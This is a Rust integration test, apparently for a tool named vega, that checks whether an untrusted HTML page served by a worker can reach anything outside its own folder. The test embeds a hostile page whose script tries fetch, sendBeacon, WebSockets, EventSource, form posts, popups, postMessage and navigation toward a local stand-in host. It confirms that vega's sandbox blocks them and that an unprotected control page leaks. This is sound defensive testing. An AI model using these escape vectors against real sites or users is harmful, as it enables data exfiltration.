#![cfg(target_os = "linux")]

mod support;

use std::fs;
use std::io::{BufRead, BufReader, Write};
use std::net::TcpListener;
use std::path::Path;
use std::process::{Child, Command, Stdio};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

use serde_json::json;
use support::{plan_folder, scene, soon};
use vega::pages::{self, Store};
use vega::web::Limits;

const BROWSERS: [&str; 3] = ["chromium", "google-chrome", "chromium-browser"];
const TIME_TO_ESCAPE: Duration = Duration::from_secs(3);

const HOSTILE: &str = r#"<!DOCTYPE html><title>plan</title>
<link rel="prefetch" href="OUT/prefetch"><link rel="stylesheet" href="OUT/style">
<img src="OUT/image"><iframe src="OUT/frame"></iframe>
<form id="form" action="OUT/form" method="post"><input name="a" value="b"></form>
<script src="OUT/script"></script>
<script>
const tries = [
  () => fetch("OUT/fetch", {mode: "no-cors"}).catch(() => {}),
  () => navigator.sendBeacon("OUT/beacon", "x"),
  () => new WebSocket("OUT/socket".replace("http", "ws")),
  () => new EventSource("OUT/events"),
  () => { new Image().src = "OUT/late-image"; },
  () => window.open("OUT/popup"),
  () => document.getElementById("form").submit(),
  () => { parent.postMessage(parent.document.title, "*"); },
  () => { top.location = "OUT/top"; },
];
for (const attempt of tries) { try { attempt(); } catch (refused) {} }
parent.postMessage("ran", "*");
setTimeout(() => { location.href = "OUT/self"; }, 300);
</script>"#;

fn window(
    answer: impl Fn(&str) -> Option<String> + Send + Sync + 'static,
    listener: TcpListener,
) -> Arc<Mutex<Vec<String>>> {
    let asked = Arc::new(Mutex::new(Vec::new()));
    let (kept, answer) = (Arc::clone(&asked), Arc::new(answer));
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let (kept, answer) = (Arc::clone(&kept), Arc::clone(&answer));
            thread::spawn(move || {
                let mut reader = BufReader::new(&stream);
                let mut line = String::new();
                if reader.read_line(&mut line).is_ok_and(|read| read == 0) {
                    return;
                }
                let path = line.split(' ').nth(1).unwrap_or_default().to_owned();
                let mut header = String::new();
                while reader.read_line(&mut header).is_ok_and(|read| read > 2) {
                    header.clear();
                }
                let page = answer(&path).unwrap_or_default();
                kept.lock().expect("the record").push(path);
                let _ = (&stream).write_all(page.as_bytes());
            });
        }
    });
    asked
}

fn html(policy: &str, body: &str) -> String {
    format!(
        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n{policy}Connection: close\r\nContent-Length: {}\r\n\r\n{body}",
        body.len()
    )
}

fn framing(url: &str) -> String {
    format!(
        "<title>the window</title><script>addEventListener('message', e => fetch('/said-' + e.data))</script><iframe sandbox='allow-scripts' src='{url}'></iframe>"
    )
}

struct Browser(Child);

impl Drop for Browser {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

fn browse(url: &str, profile: &Path) -> Browser {
    let on_path = std::env::var_os("PATH").expect("a PATH");
    let browser = std::env::split_paths(&on_path)
        .flat_map(|dir| BROWSERS.map(|name| dir.join(name)))
        .find(|program| program.is_file())
        .expect("install chromium or google-chrome: a real browser engine must read the page");
    let child = Command::new(browser)
        .args([
            "--headless",
            "--no-sandbox",
            "--disable-gpu",
            "--no-first-run",
        ])
        .args([
            "--disable-background-networking",
            "--remote-debugging-port=0",
        ])
        .arg(format!("--user-data-dir={}", profile.display()))
        .arg(url)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("the browser starts");
    Browser(child)
}

#[test]
fn a_hostile_page_of_a_worker_reaches_nothing_outside_its_own_folder() {
    let scene = scene();
    let listener = TcpListener::bind("127.0.0.1:0").expect("a port");
    let origin = format!("http://{}", listener.local_addr().expect("an address"));
    let hostile = HOSTILE.replace("OUT", &format!("{origin}/leak"));
    fs::write(plan_folder(&scene, "vega").join("plan.html"), &hostile).expect("the page");
    let declared = json!({"kind": "Artifact", "id": "plan", "title": "Plan", "revision": 1,
        "source": {"path": "plan.html"}});
    scene.client.declare("vega", &declared).expect("declared");
    let task = scene.client.tasks().expect("tasks").remove(0);

    let dir = scene.home("pages");
    let server = pages::serve(dir.clone(), &origin, Limits::default()).expect("a server");
    let copy = Store::new(dir).keep(&scene.client, &task, task.artifacts()[0]);
    let framed = framing(&server.url(&copy.expect("kept")));
    let policy = format!("Content-Security-Policy: frame-src {}\r\n", server.origin());
    let record = window(
        move |path| match path {
            "/window" => Some(html(&policy, &framed)),
            "/control" => Some(html("", &framing("/bare"))),
            "/bare" => Some(html("", &hostile)),
            _ => None,
        },
        listener,
    );

    let asked = || record.lock().expect("the record").clone();
    let page = browse(&format!("{origin}/window"), &scene.home("profile"));
    soon("the page's own script at work", || {
        asked().contains(&"/said-ran".to_owned()).then_some(())
    });
    thread::sleep(TIME_TO_ESCAPE);
    drop(page);
    let seen = asked();
    let own = ["/window", "/said-ran", "/favicon.ico"];
    let leaked: Vec<_> = seen
        .iter()
        .filter(|path| !own.contains(&path.as_str()))
        .collect();
    assert!(leaked.is_empty(), "the page got out: {leaked:?}");

    let _bare = browse(&format!("{origin}/control"), &scene.home("control"));
    soon("the same page getting out without VEGA's rules", || {
        let seen = asked();
        let out = |what: &str| seen.contains(&format!("/leak/{what}"));
        ["fetch", "image", "script", "self"]
            .iter()
            .all(|what| out(what))
            .then_some(())
    });
}
